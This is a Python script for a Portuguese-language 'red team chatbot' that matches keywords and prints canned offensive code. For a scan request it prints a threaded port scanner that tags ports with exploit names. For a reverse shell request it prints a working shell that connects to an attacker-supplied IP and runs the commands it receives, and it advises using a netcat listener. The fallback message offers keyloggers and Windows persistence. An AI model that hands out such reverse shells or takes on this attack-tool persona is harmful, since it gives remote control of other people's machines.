import sys
import time
from datetime import datetime
from colorama import init, Fore, Style

init(autoreset=True)

print("\n" + "="*110)
print(" " * 30 + "NEXUS RED TEAM CHATBOT")
print(" " * 20 + "Assistente Inteligente de Programação Ofensiva")
print("="*110)
print(f"{Fore.GREEN}Digite naturalmente. Ex: 'quero um scanner de portas avançado'{Style.RESET_ALL}\n")

def print_slow(text, delay=0.005):
    for char in text:
        sys.stdout.write(char)
        sys.stdout.flush()
        time.sleep(delay)
    print()

print_slow(f"{Fore.CYAN}NEXUS RED TEAM CHATBOT carregado.{Style.RESET_ALL}")
print_slow("Sou seu assistente de Red Teaming. Pode falar naturalmente.\n")

# ====================== MOTOR INTELIGENTE ======================

def gerar_resposta_redteam(user_input):
    input_lower = user_input.lower().strip()

    print_slow(f"\n{Fore.MAGENTA}[NEXUS] Entendido. Gerando solução Red Team...{Style.RESET_ALL}\n", 0.008)
    time.sleep(0.5)

    # === SCANNER DE PORTAS ===
    if any(x in input_lower for x in ["scanner", "scan", "porta", "portas", "escanear", "escaner"]):
        print(f"{Fore.GREEN}Aqui está um Scanner de Portas Avançado completo:{Style.RESET_ALL}\n")
        print("""```python
# NEXUS RED TEAM - Advanced Port Scanner + Vulnerability Hints
# Gerado em: """ + datetime.now().strftime("%d/%m/%Y %H:%M") + """

import socket
import threading
import argparse
from datetime import datetime
from colorama import init, Fore, Style

init(autoreset=True)

class NexusScanner:
    def __init__(self):
        self.open_ports = []
        self.critical = {445: "SMB - EternalBlue (Crítico)", 3389: "RDP - BlueKeep", 
                        22: "SSH - Brute Force", 80: "HTTP", 443: "HTTPS"}

    def scan_port(self, ip, port):
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.settimeout(1)
                if s.connect_ex((ip, port)) == 0:
                    try:
                        service = socket.getservbyport(port, "tcp")
                    except:
                        service = "unknown"
                    vuln = self.critical.get(port, "")
                    print(f"{Fore.GREEN}[+] {port:<5} OPEN → {service} {Fore.YELLOW}{vuln}")
                    self.open_ports.append((port, service, vuln))
        except:
            pass

    def scan(self, target, start=1, end=5000, threads=300):
        print(f"{Fore.CYAN}[*] Iniciando scan em {target} ({start}-{end}) | Threads: {threads}")
        threads_list = []
        for port in range(start, end + 1):
            t = threading.Thread(target=self.scan_port, args=(target, port))
            t.daemon = True
            threads_list.append(t)
            t.start()
            if len(threads_list) >= threads:
                for th in threads_list:
                    th.join()
                threads_list = []
        for th in threads_list:
            th.join()

        print(f"\\n{Fore.MAGENTA}[✓] Scan finalizado. {len(self.open_ports)} portas abertas encontradas.")

if __name__ == "__main__":
    target = input("Alvo (IP): ") or "127.0.0.1"
    scanner = NexusScanner()
    scanner.scan(target, start=1, end=1024, threads=250)
```""")

    # === REVERSE SHELL ===
    elif any(x in input_lower for x in ["reverse shell", "rev shell", "shell reverso", "c2", "backdoor"]):
        print(f"{Fore.GREEN}Aqui está um Reverse Shell simples mas funcional:{Style.RESET_ALL}\n")
        print("""```python
import socket, subprocess, os

HOST = "SEU_IP_AQUI"   # Coloque seu IP
PORT = 4444

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((HOST, PORT))

while True:
    data = s.recv(1024).decode()
    if data.lower() == "exit":
        break
    proc = subprocess.Popen(data, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
    stdout_value = proc.stdout.read() + proc.stderr.read()
    s.send(stdout_value)
s.close()
```""")
        print_slow(f"{Fore.YELLOW}Lembre-se de trocar 'SEU_IP_AQUI' pelo seu IP e usar netcat ou listener no atacante.{Style.RESET_ALL}")

    else:
        print_slow(f"{Fore.YELLOW}Ainda não tenho template automático para essa solicitação específica.")
        print_slow("Me descreva melhor o que você quer (ex: scanner de portas, reverse shell, keylogger, persistência Windows, etc.)\n")

# ====================== LOOP DO CHATBOT ======================

while True:
    try:
        user_input = input(f"{Fore.WHITE}Você → {Style.RESET_ALL}").strip()

        if user_input.lower() in ['sair', 'exit', 'quit', 'q']:
            print_slow(f"\n{Fore.RED}Sessão encerrada. Boa caçada!{Style.RESET_ALL}")
            break

        if user_input:
            gerar_resposta_redteam(user_input)

    except KeyboardInterrupt:
        print_slow(f"\n\n{Fore.RED}Chat encerrado.{Style.RESET_ALL}")
        break
    except Exception as e:
        print(f"{Fore.RED}Erro: {e}{Style.RESET_ALL}")
